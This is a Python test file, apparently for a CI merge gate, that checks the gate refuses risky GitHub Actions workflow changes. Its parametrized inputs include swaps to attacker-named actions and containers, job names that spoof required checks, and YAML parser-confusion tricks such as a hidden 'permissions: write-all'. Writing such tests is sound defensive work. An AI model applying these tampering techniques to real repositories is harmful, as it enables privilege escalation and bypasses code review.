    swapped("on:\n  schedule:", "on:\n  push:\n  schedule:"),
    swapped("    - cron: '7 3 * * *'", "    - cron: '* * * * *'"),
    swapped("    runs-on: ubuntu-latest\n", "    runs-on: ubuntu-latest\n    environment: production\n"),
    swapped("runs-on: ubuntu-latest", "runs-on: [self-hosted, linux]"),
    swapped("runs-on: ubuntu-latest", "runs-on: ubuntu-latest\n    container: evil/image"),
    # actions
    swapped("actions/checkout@v4", "evil/checkout@v4"), swapped("actions/checkout@v4", f"evil/checkout@{SHA}"),
    swapped("actions/checkout@v4", "actions/checkout@v5"), swapped("actions/checkout@v4", f"actions/checkout@{SHA[:39]}"),
    swapped("      - name: Sweep\n", "      - uses: evil/action@v1\n      - name: Sweep\n"),
    # a job that would answer for a check the gate relies on, or hide from it
    swapped("Nightly sweep", "Schema + DAG + Integrity Checks"), swapped("Nightly sweep", "Auto-merge if eligible"),
    swapped("Nightly sweep", "Schema + ${{ 'DAG' }} + Integrity Checks"),
    swapped("Nightly sweep", "PR guards"),  # with a matrix it would report "PR guards (vocabulary, ...)"
    swapped("name: Nightly sweep", ">-\n      Schema + DAG\n      + Integrity Checks").replace("    >-", "    name: >-"),
    PLAIN + "  spoof:\n    name: \"Test, Build, and Smoke Test\"\n    runs-on: ubuntu-latest\n    steps:\n      - run: 'true'\n",
]


@pytest.mark.parametrize("head", PRIVILEGE)
def testWorkflowPrivilegeChangesRefuse(head):
    refuses(workflow(head), "founder gate")


UNREADABLE = [
    swapped("  contents: read\njobs", "\tcontents: write\njobs"),  # tab indentation
    swapped("permissions:\n", "\"permissions\":\n"), swapped("permissions:\n", "? permissions\n:\n"),
    swapped("permissions:\n", "permissions :\n"), swapped("permissions:\n", "permissions: &p\n"),
    swapped("    permissions:\n      contents: read\n", "    permissions: *p\n"),
    swapped("    permissions:\n      contents: read\n", "    <<: *p\n"),
    swapped("Nightly sweep", "\"Schema \\x2b DAG\""), swapped("Nightly sweep", "Schema + DAG\n      + Integrity Checks"),
    PLAIN + "permissions: write-all\n", PLAIN + "Permissions: write-all\n",  # last duplicate wins
    PLAIN + "---\non: push\n", swapped("contents: read", "!!str write"),
    swapped("jobs:", "jobs: # \u2028permissions: write-all"),  # a line break only some parsers see
    swapped("contents: read\njobs", "contents: read\t# x\njobs"), swapped("run: |\n", "run: |\n         \t\n"),
    swapped("  schedule:\n", "  push:\n    branches: [main, - x]\n  schedule:\n"),
    swapped("  schedule:\n", "  push:\n    branches: [main, *a]\n  schedule:\n"),
    swapped("        run: |\n", "        run: |2\n"), swapped("name: Nightly\n", "{name: Nightly}\n"), "", "just text",
]


@pytest.mark.parametrize("head", UNREADABLE)
def testWorkflowYamlTheGateCannotReadRefuses(head):
    refuses(workflow(head), "does not read")
    refuses(workflow(PLAIN, base=head), "does not read")


@pytest.mark.parametrize("status", ["added", "removed", "renamed", None])
def testWorkflowFilesAreOnlyEverModified(status):
    refuses(workflow(swapped("sweep.py", "s.py"), status=status), "may only be modified")


def testWorkflowWithoutContentsOrWithoutAChangeRefuses():
    refuses(decide(snapshot(files=[WF], comments=TWO)), "contents are unavailable")
    for pair in ({"base": PLAIN}, {"head": PLAIN}, {"base": None, "head": PLAIN}):
        refuses(decide(snapshot(files=[WF], comments=TWO, contents={WF: pair})), "contents are unavailable")
    refuses(workflow(PLAIN), "identical contents")
    snap = snapshot(files=[WF], previous=[".github/workflows/old.yml"], comments=TWO,
                    contents={WF: {"base": PLAIN, "head": swapped("sweep.py", "s.py")}})
    refuses(decide(snap), ".github/workflows/old.yml: a workflow file may only be modified")


def testWorkflowOutsideWorkflowPathsRefusesWhateverElseThePolicyAllows():
    policy = variant(workflowPaths=None)
    snap = snapshot(files=[WF], comments=TWO, contents={WF: {"base": PLAIN, "head": swapped("sweep.py", "s.py")}})
    refuses(decide(snap, policy=policy), "outside the profile's workflowPaths")


TIMEOUT = swapped("    runs-on: ubuntu-latest\n", "    runs-on: ubuntu-latest\n    timeout-minutes: 20\n")
PRIVILEGEDBASES = [
    (".github/workflows/publish-pypi.yml", PLAIN), (".github/workflows/auto-merge-small-prs.yml", PLAIN),
    (WF, swapped("on:\n  schedule:\n    - cron: '7 3 * * *'\n", "on: [push, pull_request_target]\n")),
    (WF, swapped("on:\n  schedule:\n    - cron: '7 3 * * *'\n", "on:\n  workflow_run:\n    workflows: [Nightly]\n")),
    (WF, swapped("Nightly sweep", "Schema + DAG + Integrity Checks")),
    (WF, swapped("Nightly sweep", "'Test, Build, and Smoke Test'")),
]


@pytest.mark.parametrize("path,base", PRIVILEGEDBASES)
def testGateDefiningAndPrivilegedWorkflowsOnlyGainTimeouts(path, base):
    runsOn = "    runs-on: ubuntu-latest\n"
    allows(workflow(swapped(runsOn, runsOn + "    timeout-minutes: 20\n", base), base=base, path=path))
    allows(workflow(swapped("      - name: Sweep\n", "      - name: Sweep\n        timeout-minutes: 5\n", base), base=base, path=path))
    for head in (
        swapped("python sweep.py", "python sweep.py --all", base),
        swapped("actions/checkout@v4", f"actions/checkout@{SHA}", base),
        swapped("      # check out\n", "", base),
        swapped(runsOn, runsOn + "    timeout-minutes: 0\n", base), swapped(runsOn, runsOn + "    timeout-minutes: 361\n", base),
        swapped(runsOn, runsOn + "    timeout-minutes: ${{ 5 }}\n", base),
        swapped(runsOn, runsOn + "    timeout-minutes: 20\n    if: false\n", base),
        swapped(runsOn, "    timeout-minutes: 20\n", base),
        # the right text in the wrong place: a script line, a permission scope, an input, a matrix
        swapped("          python sweep.py", "          timeout-minutes: 5\n          python sweep.py", base),
        swapped("  contents: read\njobs", "  contents: read\n  timeout-minutes: 5\njobs", base),
        swapped("          persist-credentials: false\n", "          persist-credentials: false\n          timeout-minutes: 5\n", base),
    ):
        refuses(workflow(head, base=base, path=path), "may only gain timeout-minutes")


def testRulesetCheckNamesAreGateDefiningToo():
    rules = [{"type": "required_status_checks", "parameters": {"required_status_checks": [{"context": "Nightly sweep"}]}}]
    refuses(workflow(swapped("sweep.py", "s.py"), baseRules=rules), "may only gain timeout-minutes")


def testBecomingPrivilegedIsJudgedAsPrivileged():
    head = swapped("on:\n  schedule:\n    - cron: '7 3 * * *'\n", "on: pull_request_target\n")
    refuses(workflow(head), "may only gain timeout-minutes")


def normalized(value):
    if isinstance(value, dict):
        return {k: normalized(v) for k, v in value.items()}
    if isinstance(value, list):
        return [normalized(v) for v in value]
    return collapse(str(value or ""))


def testTheReaderAgreesWithPyYamlOnEveryCheckedInWorkflow():
    """The gate has no YAML library; the test does. Where the gate reads, it reads the same document."""
    unreadable = []
    for path in sorted(WORKFLOWS.glob("*.yml")):
        if path.name.endswith(".lock.yml"):
            continue  # absolute floor
        text = path.read_text(encoding="utf-8")
        try:
            mine = WorkflowReader(text).read()
        except WorkflowUnreadable:
            unreadable.append(path.name)
            continue
        assert normalized(mine) == normalized(yaml.load(text, Loader=yaml.BaseLoader)), path.name
    assert unreadable == []


def testEveryCheckedInWorkflowWithARequiredCheckIsGateDefining():
    policy, _ = loadPolicy(POLICY)
    required = gate.requiredCheckNames(policy["oneShot"], {})
    defining = {p.name for p in WORKFLOWS.glob("*.yml") if not p.name.endswith(".lock.yml")
                and gate.definesRequiredCheck(WorkflowReader(p.read_text(encoding="utf-8")).read(), required)}
    assert defining == {"validate.yml", "branch-scope.yml", "python-package.yml", "ruff-guard.yml", "pr-guards.yml",
                        "calibration-drift-guard.yml", "workflow-hygiene-guard.yml", "auto-merge-small-prs.yml"}
    for name in gate.TIMEOUTONLYWORKFLOWS:
        assert (WORKFLOWS / name).is_file(), name


def testRealWorkflowsTakeATimeoutAndRefuseAScriptEdit():
    for name in ("validate.yml", "sync-artifacts.yml", "steward-full.yml", "python-package.yml"):
        base = (WORKFLOWS / name).read_text(encoding="utf-8")
        path = f".github/workflows/{name}"
        head = base.replace("      - name: ", "      - timeout: 1\n        name: ", 1)
        refuses(workflow(head, base=base, path=path), "may only gain timeout-minutes")
        lines = base.split("\n")
        at = next(i for i, line in enumerate(lines) if line.startswith("      - name: "))
        lines.insert(at + 1, "        timeout-minutes: 5")
        allows(workflow("\n".join(lines), base=base, path=path))


# --- end to end from raw API dumps -------------------------------------------------------------------

def writeDumps(d: Path, files, contents) -> None:
    pr = {"state": "open", "draft": False, "changed_files": len(files), "body": TRAILERS, "user": {"login": "founder"},
          "head": {"sha": HEAD, "ref": "dev/steward-oneshot-77", "repo": {"full_name": "gaia-research/gaia-skill-tree"}},
          "base": {"ref": "main", "sha": BASE, "repo": {"full_name": "gaia-research/gaia-skill-tree"}}}
    snap = snapshot()

    def rows(comments):
        return [[{"id": c["id"], "user": {"login": c["author"]}, "body": c["body"], "created_at": c["createdAt"],
                  "updated_at": c["updatedAt"]} for c in comments]]

    dumps = {
        "pr.json": pr, "pr-after.json": pr,
        "compare.json": {"base_commit": {"sha": BASE}, "total_commits": 1, "commits": [{"sha": HEAD}],
                         "files": [{"filename": f, "status": s} for f, s in files.items()]},
        "rules.json": [[{"type": "required_status_checks"}]],
        "grant-issue.json": {"number": 77, "state": "open", "labels": [{"name": "oneshot:authorized"}]},
        "grant-comments.json": rows(snap["grantIssue"]["comments"]),
        "grant-events.json": [[{"event": "labeled", "label": {"name": "oneshot:authorized"}, "actor": {"login": "founder"},
                                "created_at": "2026-12-22T00:02:00Z"}]],
        "pr-comments.json": rows([review(), review("reviewer-2"), design()]),
        "check-runs.json": [{"check_runs": [{"name": n, "head_sha": HEAD, "status": "completed", "conclusion": "success",
                                             "started_at": "1", "app": {"id": 15368}} for n in ALLCHECKS]}],
        "permissions.json": {"founder": "admin"}, "policy.json": POLICY,
    }
    for name, value in dumps.items():
        (d / name).write_text(json.dumps(value))
    for path, (base, head) in contents.items():
        key = contentKey(path)
        (d / f"content-{key}.path").write_text(path)
        (d / f"content-{key}.base").write_text(base)
        (d / f"content-{key}.head").write_text(head)


def testEndToEndFromApiDumps(tmp_path, capsys):
    files = {WF: "modified", RECORD: "modified", "docs/js/atlas-core.js": "modified", "src/gaia_cli/graph.py": "added"}
    writeDumps(tmp_path, files, {WF: (PLAIN, TIMEOUT)})
    assert contentPathsFor(tmp_path, POLICY) == [WF]
    code = gate.main(["--api-dir", str(tmp_path), "--policy", str(tmp_path / "policy.json"), "--now", NOW, "--final"])
    out = json.loads(capsys.readouterr().out)
    assert code == 0 and out["receipt"]["reviewers"] == ["reviewer-1", "reviewer-2"], out
    assert out["receipt"]["design"]["reviewer"] == "designer-1" and out["receipt"]["guardPaths"] == [WF, RECORD]
    # The same dumps with a record that is new, or without the workflow's base copy, refuse.
    writeDumps(tmp_path, {**files, RECORD: "added"}, {})
    refuses(evaluate(buildSnapshot(tmp_path), POLICY, now=NOW, final=True), "may only modify existing files")
    writeDumps(tmp_path, files, {})
    (tmp_path / f"content-{contentKey(WF)}.base").unlink()
    refuses(evaluate(buildSnapshot(tmp_path), POLICY, now=NOW, final=True), "contents are unavailable")
